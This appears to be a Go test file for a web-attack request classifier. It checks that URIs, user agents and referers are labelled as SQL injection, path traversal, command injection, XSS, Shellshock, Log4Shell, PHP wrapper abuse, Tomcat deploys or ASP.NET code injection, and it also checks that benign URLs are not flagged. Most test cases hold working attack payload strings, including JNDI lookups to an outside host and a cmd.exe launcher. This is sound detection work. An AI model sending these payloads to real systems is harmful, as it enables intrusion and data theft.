package webattack

import (
	"strings"
	"testing"
)

func TestClassify_Attacks(t *testing.T) {
	cases := []struct {
		name, uri, ua string
		want          string
	}{
		{"union select", "/item.php?id=1+UNION+ALL+SELECT+1,2,3--", "", SQLInjection},
		{"double-encoded union", "/item.php?id=1%2520union%2520select%25201", "", SQLInjection},
		{"boolean", "/login.php?u=admin'%20or%20'1'='1", "", SQLInjection},
		{"information_schema", "/a?x=(select+table_name+from+information_schema.tables)", "", SQLInjection},
		{"time based", "/a?id=1;select+sleep(5)", "", SQLInjection},
		{"traversal", "/view?file=../../../../etc/passwd", "", PathTraversal},
		{"encoded traversal", "/view?file=..%2f..%2f..%2fetc%2fpasswd", "", PathTraversal},
		{"php wrapper", "/index.php?page=php://filter/convert.base64-encode/resource=config", "", PathTraversal},
		{"command", "/ping.php?host=127.0.0.1;cat+/etc/hostname", "", CommandInjection},
		{"command substitution", "/ping.php?host=$(id)", "", CommandInjection},
		{"shellshock", "/cgi-bin/x.cgi?a=() { :;}; /bin/id", "", CommandInjection},
		{"xss", "/search?q=<script>alert(1)</script>", "", CrossSiteScripting},
		{"known shell name", "/uploads/c99.php", "", WebShell},
		{"command parameter", "/uploads/a.php?cmd=whoami", "", WebShell},
		{"scanner", "/", "sqlmap/1.4#stable (http://sqlmap.org)", Scanner},
		{"admin probe", "/phpmyadmin/index.php", "", AdminInterfaceProbe},
		{"env file", "/.env", "", AdminInterfaceProbe},
	}
	for _, c := range cases {
		got := Classify(c.uri, c.ua)
		if !contains(got, c.want) {
			t.Errorf("%s: %q classified %v, want %s", c.name, c.uri, got, c.want)
		}
	}
}

func TestClassify_OrdinaryRequestsAreNotFlagged(t *testing.T) {
	for _, uri := range []string{
		"/", "/feed/", "/index.php?page=2", "/blog/select-a-theme", "/img/original/b99357a12d06862c0af2b98640b8bb3d-.jpg",
		"/wp-content/themes/optimize/css/style.css?ver=1.2", "/search?q=union+of+states", "/shop?id=5&sort=name",
		"/a?x=1&id=5&cat=books", "/docs/where-and-how.html", "/news?q=O%27Reilly", "/cgi-bin/count.cgi?df=site.dat",
		"/p?name=a&sh=1", "/download?file=report.pdf", "/api/v1/users/42/orders?limit=10",
	} {
		if got := Classify(uri, "Mozilla/5.0 (X11; Linux x86_64) Firefox/115.0"); len(got) != 0 {
			t.Errorf("%q must not be flagged, got %v", uri, got)
		}
	}
}

func TestDecode_DoesNotLoopOrPanicOnGarbage(t *testing.T) {
	for _, s := range []string{"%", "%zz", "%2", "%25252525252525", strings.Repeat("%25", 500), "\x00\xff", ""} {
		_ = Decode(s)
		_ = Classify(s, s)
	}
	if got := Decode("a%2520b"); got != "a b" {
		t.Errorf("double-encoded space: %q", got)
	}
	if got := Decode("100%+off"); got != "100% off" {
		t.Errorf("stray percent: %q", got)
	}
}

func TestClassify_IsSortedAndDeduplicated(t *testing.T) {
	got := Classify("/x.php?cmd=id;cat+/etc/passwd&a=union+select+1", "nikto")
	for i := 1; i < len(got); i++ {
		if got[i-1] >= got[i] {
			t.Fatalf("not strictly sorted: %v", got)
		}
	}
}

func TestClassifyRequest_ExtendedExploitCoverage(t *testing.T) {
	cases := []struct {
		name, uri, ua, ref string
		extra              []string
		want               string
	}{
		{"xss percent-encoded script", "/search?q=%3cscript%3ealert(1)%3c/script%3e", "", "", nil, CrossSiteScripting},
		{"xss document.cookie in referer", "/page", "Mozilla/5.0", "https://ref.example/?x=document.cookie", nil, CrossSiteScripting},
		{"xss alert in query", "/search?q=alert(1)", "", "", nil, CrossSiteScripting},
		{"xss onerror in referer", "/home", "", "https://ref.example/?a=onerror=fetch(1)", nil, CrossSiteScripting},
		{"shellshock in user-agent", "/cgi-bin/status", "() { :; }; /bin/bash -c 'id'", "", nil, Shellshock},
		{"shellshock bare prefix in referer", "/index.html", "Mozilla/5.0", "() { echo pwn", nil, Shellshock},
		{"shellshock in uri", "/cgi-bin/x.cgi?a=() { :;}; /bin/id", "", "", nil, Shellshock},
		{"ssti jinja math", "/render?name={{7*7}}", "", "", nil, TemplateInjection},
		{"log4shell raw jndi in ua", "/", "${jndi:ldap://198.51.100.9/a}", "", nil, TemplateInjection},
		{"log4shell percent-encoded in uri", "/login?u=%24%7Bjndi:rmi://198.51.100.9/x%7D", "", "", nil, TemplateInjection},
		{"log4shell in referer", "/", "Mozilla/5.0", "https://example.test/?x=${jndi:dns://example.invalid/a}", nil, TemplateInjection},
		{"nextjs middleware bypass header in extra", "/api/admin/users", "Mozilla/5.0", "", []string{"x-middleware-subrequest: middleware"}, MiddlewareBypass},
		{"nextjs middleware bypass in uri", "/api/admin?x-middleware-subrequest=1", "", "", nil, MiddlewareBypass},
		{"php eval base64_decode", "/index.php?x=eval(base64_decode('aWQ='))", "", "", nil, PHPCGIExploit},
		{"php system call", "/index.php?x=system('id')", "", "", nil, PHPCGIExploit},
		{"php passthru call", "/index.php?x=passthru('uname')", "", "", nil, PHPCGIExploit},
		{"php shell_exec call", "/index.php?x=shell_exec('whoami')", "", "", nil, PHPCGIExploit},
		{"php input wrapper", "/index.php?page=php://input", "", "", nil, PHPCGIExploit},
		{"php filter wrapper", "/index.php?page=php://filter/convert.base64-encode/resource=index.php", "", "", nil, PHPCGIExploit},
		{"expect wrapper", "/index.php?page=expect://id", "", "", nil, PHPCGIExploit},
		{"data text/plain wrapper", "/index.php?page=data://text/plain;base64,PD9waHA=", "", "", nil, PHPCGIExploit},
		{"php-cgi allow_url_include", "/cgi-bin/php-cgi?-d+allow_url_include=1+-d+auto_prepend_file=php://input", "", "", nil, PHPCGIExploit},
		{"cgi-bin bash probe", "/cgi-bin/bash", "", "", nil, PHPCGIExploit},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := ClassifyRequest(c.uri, c.ua, c.ref, c.extra...)
			if !contains(got, c.want) {
				t.Errorf("%s: got %v, want %s", c.name, got, c.want)
			}
		})
	}
}

func TestNextJSProbeAndAdminHelpers(t *testing.T) {
	if !IsNextJSProbe("/_next/data/build123/admin.json", "200") {
		t.Error("/_next/data/ should be treated as Next.js probing")
	}
	if !IsNextJSProbe("/_next/static/chunks/middleware.js", "200") {
		t.Error("middleware chunk request should be treated as Next.js probing")
	}
	if !IsNextJSProbe("/_next/static/chunks/missing.js", "404") {
		t.Error("404 under /_next/static/ should be treated as probing")
	}
	if IsNextJSProbe("/_next/static/chunks/app-1234.js", "200") {
		t.Error("ordinary 200 static JS bundle must not be treated as probing")
	}
	if IsNextJSProbe("/_next/image?url=%2Flogo.png", "200") {
		t.Error("ordinary 200 /_next/image must not be treated as probing")
	}
	if !IsSensitiveAdmin2xx("/api/admin/users", "200") || !IsSensitiveAdmin2xx("/admin", "200") {
		t.Error("200 on /api/admin or /admin must match")
	}
	if IsSensitiveAdmin2xx("/api/admin/users", "403") || IsSensitiveAdmin2xx("/api/public", "200") {
		t.Error("403 or non-admin route must not match")
	}
}

func TestWebCVEAndExploitIndicators(t *testing.T) {
	// 1. Atlassian / Velocity OGNL template endpoint
	if !IsTemplateEndpointExploit("POST", "/template/aui/text-inline.vm", "Mozilla/5.0") {
		t.Error("POST /template/aui/text-inline.vm must match")
	}
	if IsTemplateEndpointExploit("GET", "/template/aui/text-inline.vm", "Mozilla/5.0") {
		t.Error("GET /template/aui/text-inline.vm must not match")
	}
	if !IsTemplateEndpointExploit("POST", "/template/custom/render.vm", "python-requests/2.28.2") {
		t.Error("POST /template/*.vm with scripted UA must match")
	}
	if IsTemplateEndpointExploit("POST", "/template/custom/render.vm", "Mozilla/5.0 (X11; Linux x86_64)") {
		t.Error("single browser POST to generic .vm template must not match without repetition")
	}
	if !IsVelocityTemplatePost200("POST", "/template/custom/render.vm", "200") {
		t.Error("POST 200 to /template/*.vm should be tracked for repetition")
	}

	// 2. CI/CD auth bypass (;jsp) and pluginUpload.html + /plugins/.../*.jsp
	if got := Classify("/hax?jsp=/app/rest/users;.jsp", ""); !contains(got, AuthBypassWebshell) {
		t.Errorf(";.jsp auth bypass got %v, want %s", got, AuthBypassWebshell)
	}
	if got := Classify("/app/rest/server;.jsp", ""); !contains(got, AuthBypassWebshell) {
		t.Errorf("direct ;.jsp path bypass got %v, want %s", got, AuthBypassWebshell)
	}
	if !IsPluginUploadRequest("/admin/pluginUpload.html") || !IsPluginJSPExecution("/plugins/shell/cmd.jsp") {
		t.Error("pluginUpload.html and /plugins/.../*.jsp helpers must match")
	}
	if IsPluginJSPExecution("/plugins/alertlist/module.js") {
		t.Error("non-JSP plugin static JS asset must not match")
	}

	// 3. Grafana plugin/static path traversal (raw and URL-encoded)
	for _, uri := range []string{
		"/public/plugins/alertlist/../../../../../../../../etc/passwd",
		"/public/plugins/alertlist/%2e%2e/%2e%2e/conf/defaults.ini",
		"/public/plugins/text/..%2f..%2f..%2fetc%2fgrafana%2fgrafana.ini",
	} {
		if got := Classify(uri, ""); !contains(got, PathTraversal) {
			t.Errorf("%q got %v, want %s", uri, got, PathTraversal)
		}
	}
	if got := Classify("/public/plugins/alertlist/module.js", "Mozilla/5.0"); len(got) != 0 {
		t.Errorf("benign Grafana plugin JS flagged: %v", got)
	}
}

func TestIsTomcatManagerDeploy(t *testing.T) {
	positives := []struct {
		method, uri, status string
	}{
		{"POST", "/manager/html/upload", "200"},
		{"POST", "/manager/html/upload?org.apache.catalina.filters.CSRF_NONCE=ABC123", "200"},
		{"PUT", "/manager/text/deploy?path=/shell&update=true", "200"},
		{"PUT", "/manager/text/deploy?path=/app", "201"},
		{"post", "/tomcat/manager/html/upload", "200"},
	}
	for _, c := range positives {
		if !IsTomcatManagerDeploy(c.method, c.uri, c.status) {
			t.Errorf("expected IsTomcatManagerDeploy(%q, %q, %q) = true", c.method, c.uri, c.status)
		}
	}

	negatives := []struct {
		method, uri, status string
	}{
		{"GET", "/manager/html/upload", "200"},
		{"POST", "/manager/html/upload", "401"},
		{"POST", "/manager/html/upload", "403"},
		{"POST", "/manager/html/upload", "404"},
		{"POST", "/manager/text/deploy?path=/app", "200"},
		{"PUT", "/manager/html/upload", "200"},
		{"PUT", "/manager/text/deploy?path=/app", "401"},
		{"POST", "/app/upload", "200"},
	}
	for _, c := range negatives {
		if IsTomcatManagerDeploy(c.method, c.uri, c.status) {
			t.Errorf("expected IsTomcatManagerDeploy(%q, %q, %q) = false", c.method, c.uri, c.status)
		}
	}
}

func TestClassifyASPNetCodeInjection(t *testing.T) {
	payload := `/(X(A))/:%E2%80%9D,1)%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20c=HttpContext.Current%E2%80%A8Dim%20i%20As%20New%20Diagnostics.ProcessStartInfo(%E2%80%9Ccmd.exe%E2%80%9D,c.Request.Headers(%E2%80%9CX-Cmd%E2%80%9D))%E2%80%A8End%20Sub/default.aspx`
	cats := Classify(payload, "")
	if !contains(cats, ASPNetCodeInjection) {
		t.Fatalf("expected %s in categories, got %v", ASPNetCodeInjection, cats)
	}
	techs := Techniques(ASPNetCodeInjection)
	if !contains(techs, "T1190") || !contains(techs, "T1059") {
		t.Errorf("unexpected techniques for %s: %v", ASPNetCodeInjection, techs)
	}

	benign := `/(S(lit3py55t21z5v55vlm25s55))/default.aspx?page=2`
	if got := Classify(benign, "Mozilla/5.0"); contains(got, ASPNetCodeInjection) {
		t.Errorf("benign ASP.NET cookieless session URL triggered FP: %v", got)
	}
}

func TestBenignStaticRelativePathNotFlaggedAsTraversal(t *testing.T) {
	benignURLs := []string{
		"/assets/css/../../images/overlay.png",
		"/static/styles/v2/../../img/background.jpg",
		"/themes/default/css/../fonts/icons.woff2?v=1.2",
	}
	for _, u := range benignURLs {
		if cats := Classify(u, "Mozilla/5.0"); contains(cats, PathTraversal) {
			t.Errorf("benign in-root static asset %q triggered PathTraversal FP: %v", u, cats)
		}
	}

	maliciousURLs := []string{
		"/assets/../../../etc/passwd",
		"/assets/css/../../admin/config.php",
		"/download?file=../../images/overlay.png",
		`/assets/css/..\..\images\overlay.png`,
		"/../../images/overlay.png",
	}
	for _, u := range maliciousURLs {
		if cats := Classify(u, "Mozilla/5.0"); !contains(cats, PathTraversal) {
			t.Errorf("malicious traversal %q was NOT flagged as PathTraversal: %v", u, cats)
		}
	}
}

func contains(l []string, s string) bool {
	for _, x := range l {
		if x == s {
			return true
		}
	}
	return false
}
